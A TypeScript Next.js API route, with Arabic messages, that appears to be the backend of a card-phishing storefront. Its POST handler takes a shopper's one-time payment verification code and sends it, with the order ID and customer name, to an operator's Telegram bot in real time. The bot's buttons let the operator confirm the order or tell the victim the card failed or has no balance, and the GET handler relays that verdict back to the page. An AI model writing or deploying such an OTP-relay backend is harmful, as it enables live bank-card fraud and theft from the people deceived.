import { NextRequest, NextResponse } from "next/server";
import { getOrderBot, sendTelegramMessage } from "../../lib/telegramBots";
import { updateVerifyStatusLocally, fetchVerifyStatus } from "../../lib/verifyStatus";

export const dynamic = "force-dynamic";

const attempts = new Map<string, { count: number; firstAt: number; lastAt: number }>();
const MAX_ATTEMPTS = 100;
const WINDOW_MS = 10 * 60 * 1000;
const MAX_ATTEMPT_ENTRIES = 1000;

function pruneAttempts(now: number) {
  if (attempts.size < MAX_ATTEMPT_ENTRIES) return;
  for (const [k, v] of attempts.entries()) {
    if (now - v.firstAt > WINDOW_MS) attempts.delete(k);
  }
  if (attempts.size >= MAX_ATTEMPT_ENTRIES) {
    const oldestKey = attempts.keys().next().value;
    if (oldestKey !== undefined) attempts.delete(oldestKey);
  }
}

// GET /api/verify?orderId=XXXX - Check live verification status
export async function GET(req: NextRequest) {
  const { searchParams } = new URL(req.url);
  const orderId = searchParams.get("orderId");

  if (!orderId) {
    return NextResponse.json({ ok: false, error: "Missing orderId" }, { status: 400 });
  }

  const status = await fetchVerifyStatus(orderId);
  return NextResponse.json({
    ok: true,
    success: true,
    orderId,
    status,
    waitMode: "standard",
  });
}

// POST /api/verify - Customer submits OTP code
export async function POST(req: NextRequest) {
  const body = await req.json().catch(() => ({}));
  const { code, orderId, customerName, phone, amount } = body;

  if (!code || !orderId) {
    return NextResponse.json({ ok: false, error: "بيانات ناقصة" }, { status: 400 });
  }

  const cleanOrderId = String(orderId).trim();
  const now = Date.now();
  const entry = attempts.get(cleanOrderId);

  if (entry) {
    if (now - entry.firstAt > WINDOW_MS) {
      attempts.delete(cleanOrderId);
    } else {
      if (entry.count >= MAX_ATTEMPTS) {
        return NextResponse.json({ ok: false, error: "تجاوزت الحد المسموح من المحاولات" }, { status: 429 });
      }
      entry.count += 1;
      entry.lastAt = now;
    }
  }

  if (!attempts.has(cleanOrderId)) {
    pruneAttempts(now);
    attempts.set(cleanOrderId, { count: 1, firstAt: now, lastAt: now });
  }

  const currentStatus = await fetchVerifyStatus(cleanOrderId);
  if (currentStatus !== "card_error" && currentStatus !== "balance_error") {
    updateVerifyStatusLocally(cleanOrderId, "pending");
  }

  const targetBot = getOrderBot(cleanOrderId);
  const cleanCustomer = (customerName || "").trim() || "عميل المتجر";

  const text = [
    `🔐 كود تحقق جديد`,
    `━━━━━━━━━━━━━━━━━━`,
    `🆔 رقم الطلب: <code>${cleanOrderId}</code>`,
    `👤 اسم العميل: ${cleanCustomer}`,
    ``,
    `📟 الكود: <code>${code}</code>`,
  ].join("\n");

  const sent = await sendTelegramMessage(targetBot, {
    text,
    reply_markup: {
      inline_keyboard: [
        [
          { text: "✅ تأكيد الطلب", callback_data: `v_app_${cleanOrderId}` },
        ],
        [
          { text: "💳 مشكلة بالبطاقة", callback_data: `v_card_${cleanOrderId}` },
          { text: "💰 لا يوجد رصيد", callback_data: `v_bal_${cleanOrderId}` },
        ],
        [
          { text: `📋 نسخ الكود (${code})`, copy_text: { text: String(code) } },
        ],
      ],
    },
  });

  return NextResponse.json({
    ok: sent,
    success: sent,
    orderId: cleanOrderId,
    status: "pending",
    waitMode: "standard",
  });
}
